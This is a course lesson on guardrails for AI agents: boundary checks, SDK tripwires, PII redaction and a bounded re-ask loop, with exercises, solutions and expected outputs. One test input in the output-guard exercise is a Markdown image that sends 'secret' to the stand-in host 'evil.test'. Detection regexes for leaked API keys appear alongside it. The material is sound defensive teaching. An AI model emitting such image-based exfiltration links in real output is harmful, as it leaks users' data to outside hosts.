---
title: Guardrails and output validation
description: Input and output guardrails around an agent - schema validation, PII and secret redaction, policy checks, tripwires that halt a run - where to put them in the loop, and how SDK guardrails work.
minutes: 14
objectives:
  - Place guardrails at input, tool-call, tool-result and output boundaries
  - Implement output validation with redaction and a tripwire
  - Explain SDK guardrails (OpenAI Agents SDK, NeMo Guardrails, Guardrails AI) at a high level
---

## Explain it like I'm 10

Guardrails are checks placed around an agent: on what the user sends in, on each tool call, on what tools send back, and on the final answer. They make sure answers have the right shape, hide private details, and stop the run completely if something dangerous shows up.

It is like a bag check at the school gate and again at the exit. On the way in you check for anything not allowed. On the way out you check nothing secret leaves. A tripwire is the fire alarm: everybody stops at once.

Tiny example from the lesson: the agent must return an invoice as JSON with a number "total" and a currency of EUR or USD. Its first reply is chatty text, its second has the total as a string, so each time it is told exactly what to fix. The third reply passes. Retries are limited, then it fails closed. An output containing a secret key like "sk-..." is blocked before anyone sees it.

Words to know:
- Guardrail: an automatic check on an agent's input or output.
- Schema validation: checking data has the expected fields and types.
- PII: details that identify a real person, like an email address.
- Redaction: hiding sensitive text, such as replacing a card number with [card].
- Tripwire: a guard that halts the whole run when triggered.
- Re-ask: sending the model its mistakes and asking it to try again.
- Fail closed: when unsure, block rather than allow.

## Four boundaries

```text
user input --[input guard]--> agent loop --[tool-call guard]--> tool --[tool-result guard]--> agent --[output guard]--> user / downstream
```

| Boundary | Checks |
|---|---|
| Input | off-topic or abusive requests, direct injection attempts, size limits |
| Tool call (pre) | permission policy, argument validation, business rules (amount limits), approval |
| Tool result (post) | strip or mark untrusted content, size limits, secrets in results |
| Output | schema validity, PII/secret leakage, policy (no legal advice), grounding, unsafe URLs |

Guardrails can be **code** (regex, schemas, allow-lists: fast, deterministic) or **models** (a small
classifier or LLM judge: flexible, slower, fallible). Prefer code where possible.

## SDK shapes

```python
# OpenAI Agents SDK: input guardrail with a tripwire
from agents import Agent, GuardrailFunctionOutput, InputGuardrailTripwireTriggered, Runner, input_guardrail

@input_guardrail
async def no_homework(ctx, agent, user_input):
    is_homework = "solve my homework" in str(user_input).lower()    # usually a small classifier agent
    return GuardrailFunctionOutput(output_info={"homework": is_homework}, tripwire_triggered=is_homework)

support = Agent(name="Support", instructions="Help with Acme products.", input_guardrails=[no_homework])
try:
    await Runner.run(support, "Please solve my homework")
except InputGuardrailTripwireTriggered:
    print("blocked")
```

Other tools: NVIDIA NeMo Guardrails (Colang flows for topical and safety rails), Guardrails AI
(validators on structured output), Llama Guard / ShieldGemma style safety classifiers, and provider
moderation endpoints.

## Validating structured output

When the agent's output feeds another system, validate it like any untrusted input: parse, check the
schema, check business rules, and on failure either **re-ask** the model with the errors (bounded) or
fail closed.

```python run
import re

EMAIL = re.compile(r"[\w.+-]+@[\w-]+\.[\w.]+")
CARD = re.compile(r"\b(?:\d[ -]?){13,16}\b")

def redact(text):
    text = EMAIL.sub("[email]", text)
    return CARD.sub("[card]", text)

def validate_reply(raw):
    try:
        data = json.loads(raw)
    except json.JSONDecodeError as e:
        return None, f"not JSON: {e.msg}"
    missing = [k for k in ("answer", "confidence") if k not in data]
    if missing:
        return None, f"missing fields {missing}"
    if not 0 <= data["confidence"] <= 1:
        return None, "confidence must be within [0, 1]"
    data["answer"] = redact(data["answer"])
    return data, None

for raw in ['{"answer": "Mail bob@acme.io, card 4111 1111 1111 1111", "confidence": 0.8}',
            '{"answer": "ok"}', 'Sure! Here is JSON: {...}', '{"answer": "x", "confidence": 3}']:
    print(validate_reply(raw))
```

## Exercise: output guard with a tripwire

Write `guard(output)` returning `("blocked", reason)` if the output contains any secret pattern (a
string starting `sk-` followed by 8+ alphanumerics, or `AKIA` followed by 16 uppercase letters/digits),
`("blocked", "external image")` if it contains a Markdown image whose URL is not on
`https://cdn.acme.test/`, and otherwise `("ok", output)`. Check secrets first.

```python exercise id=guard
import re

def guard(output):
    # TODO
    return ("ok", output)

print(guard("Your key is sk-abcdef123456"))
print(guard("creds AKIAABCDEFGHIJKLMNOP done"))
print(guard("See ![chart](https://evil.test/x.png?d=secret)"))
print(guard("See ![chart](https://cdn.acme.test/c.png)"))
```

```text expect id=guard
('blocked', 'secret')
('blocked', 'secret')
('blocked', 'external image')
('ok', 'See ![chart](https://cdn.acme.test/c.png)')
```

```python solution id=guard
import re

SECRET = re.compile(r"sk-[A-Za-z0-9]{8,}|AKIA[A-Z0-9]{16}")
IMAGE = re.compile(r"!\[[^\]]*\]\(([^)]+)\)")

def guard(output):
    if SECRET.search(output):
        return ("blocked", "secret")
    for url in IMAGE.findall(output):
        if not url.startswith("https://cdn.acme.test/"):
            return ("blocked", "external image")
    return ("ok", output)

print(guard("Your key is sk-abcdef123456"))
print(guard("creds AKIAABCDEFGHIJKLMNOP done"))
print(guard("See ![chart](https://evil.test/x.png?d=secret)"))
print(guard("See ![chart](https://cdn.acme.test/c.png)"))
```

## Structured final output: constrain, validate, re-ask

When the agent's final answer feeds another system, use three layers:

1. **Constrain** generation where the provider supports it: Anthropic structured outputs
   (`output_config: {"format": {"type": "json_schema", "schema": ...}}`, or `client.messages.parse()`
   with a Pydantic model), OpenAI `response_format` / `text.format` with a strict JSON schema, or the
   OpenAI Agents SDK `output_type=MyModel`. Constrained decoding guarantees **shape**, not truth.
2. **Validate** semantics in code anyway (ranges, ids that exist, totals that add up).
3. **Re-ask** with the specific errors, bounded (one or two retries), then **fail closed**.

## Exercise: a bounded re-ask loop

Write `final_output(llm, validate, max_retries)`. Call `llm(messages)`; parse the reply text as JSON and
run `validate(data)` (it returns a list of error strings). On a parse error use
`["not JSON"]`. If valid return `("ok", attempts, data)`. Otherwise append the assistant reply and a user
message `"Fix: " + "; ".join(errors)` and retry; after `max_retries` retries return
`("failed", attempts, errors)`. `attempts` counts model calls.

```python exercise id=reask
def validate(data):
    errs = []
    if not isinstance(data.get("total"), (int, float)):
        errs.append("total must be a number")
    if data.get("currency") not in ("EUR", "USD"):
        errs.append("currency must be EUR or USD")
    return errs

def final_output(llm, validate, max_retries=2):
    messages = [{"role": "user", "content": "Return the invoice as JSON {total, currency}."}]
    # TODO
    return ("failed", 0, [])

good_after_fix = ScriptedLLM([{"text": "Sure! total is 12"}, {"text": '{"total": "12", "currency": "EUR"}'},
                              {"text": '{"total": 12, "currency": "EUR"}'}])
print(final_output(good_after_fix, validate))
never = ScriptedLLM(policy=lambda m, t: {"text": '{"total": 1, "currency": "GBP"}'})
print(final_output(never, validate, max_retries=1))
```

```text expect id=reask
('ok', 3, {'total': 12, 'currency': 'EUR'})
('failed', 2, ['currency must be EUR or USD'])
```

```python solution id=reask
def validate(data):
    errs = []
    if not isinstance(data.get("total"), (int, float)):
        errs.append("total must be a number")
    if data.get("currency") not in ("EUR", "USD"):
        errs.append("currency must be EUR or USD")
    return errs

def final_output(llm, validate, max_retries=2):
    messages = [{"role": "user", "content": "Return the invoice as JSON {total, currency}."}]
    attempts, errors = 0, []
    for _ in range(max_retries + 1):
        text = llm(messages)["text"]
        attempts += 1
        try:
            data = json.loads(text)
            errors = validate(data)
        except json.JSONDecodeError:
            data, errors = None, ["not JSON"]
        if not errors:
            return ("ok", attempts, data)
        messages += [{"role": "assistant", "content": text},
                     {"role": "user", "content": "Fix: " + "; ".join(errors)}]
    return ("failed", attempts, errors)

good_after_fix = ScriptedLLM([{"text": "Sure! total is 12"}, {"text": '{"total": "12", "currency": "EUR"}'},
                              {"text": '{"total": 12, "currency": "EUR"}'}])
print(final_output(good_after_fix, validate))
never = ScriptedLLM(policy=lambda m, t: {"text": '{"total": 1, "currency": "GBP"}'})
print(final_output(never, validate, max_retries=1))
```

By hand: the first reply is not JSON, the second has a string total, the third passes, so 3 calls. In
the second case one retry means two calls, both with the wrong currency, so it fails closed.

## Interview check

**Q: Where do you put guardrails in an agent?**
> At every boundary: on user input, before each tool call (policy, validation, approval), on tool results (untrusted content, size, secrets) and on the final output (schema, PII, policy, URLs). Cheap code checks first, model-based checks where needed.

**Q: What is a tripwire guardrail?**
> A check that, when triggered, halts the run immediately (the OpenAI Agents SDK raises `InputGuardrailTripwireTriggered` / `OutputGuardrailTripwireTriggered`), rather than just annotating the output.

**Q: The agent's JSON output fails validation. What next?**
> Re-ask with the specific validation errors, bounded to one or two retries, or use constrained decoding / a forced tool schema; if it still fails, fail closed with a clear error rather than passing bad data downstream.

**Q: Why are guardrails not a complete defence against prompt injection?**
> Classifier-based guards are probabilistic and can be evaded. They are defence in depth on top of least privilege, sandboxing, approvals and breaking the lethal trifecta.

**Q: Code vs model guardrails?**
> Code (schemas, regexes, allow-lists) is fast, cheap and deterministic but narrow. Models catch semantic issues (toxicity, off-topic, ungrounded claims) but add latency, cost and false positives. Run model guards in parallel where possible.

```python setup
# Hidden helpers shared by every lesson in this track (shown in full in 01/03).
import json

def count_tokens(messages):
    """Crude, deterministic token count: words + 4 per message (real tokenizers differ)."""
    n = 0
    for m in messages:
        c = m.get("content", "")
        n += len((c if isinstance(c, str) else json.dumps(c, sort_keys=True)).split()) + 4
    return n

class ScriptedLLM:
    """Deterministic stand-in for a chat model.
    Each call returns {"text": str, "tool_calls": [{"id", "name", "args"}]}.
    The reply comes from `policy(messages, tools)` if given, else the next item of `script`."""
    def __init__(self, script=None, policy=None, name="fake-model"):
        self.script = list(script or [])
        self.policy = policy
        self.name = name
        self.calls = 0
        self.input_tokens = 0
        self.output_tokens = 0
    def __call__(self, messages, tools=None, **kw):
        self.calls += 1
        self.input_tokens += count_tokens(messages)
        if self.policy is not None:
            reply = self.policy(messages, tools or [], **kw)
        elif self.script:
            reply = self.script.pop(0)
        else:
            reply = {"text": "(script exhausted)"}
        reply = {"text": reply.get("text", ""), "tool_calls": list(reply.get("tool_calls", []))}
        self.output_tokens += len(reply["text"].split()) + 5 * len(reply["tool_calls"])
        return reply

def call(name, id="c1", **args):
    """Build one tool call the way a model would emit it."""
    return {"id": id, "name": name, "args": args}

def last_user(messages):
    return next(m["content"] for m in reversed(messages) if m["role"] == "user")

def tool_results(messages):
    """All tool-result messages so far, oldest first."""
    return [m for m in messages if m["role"] == "tool"]
```
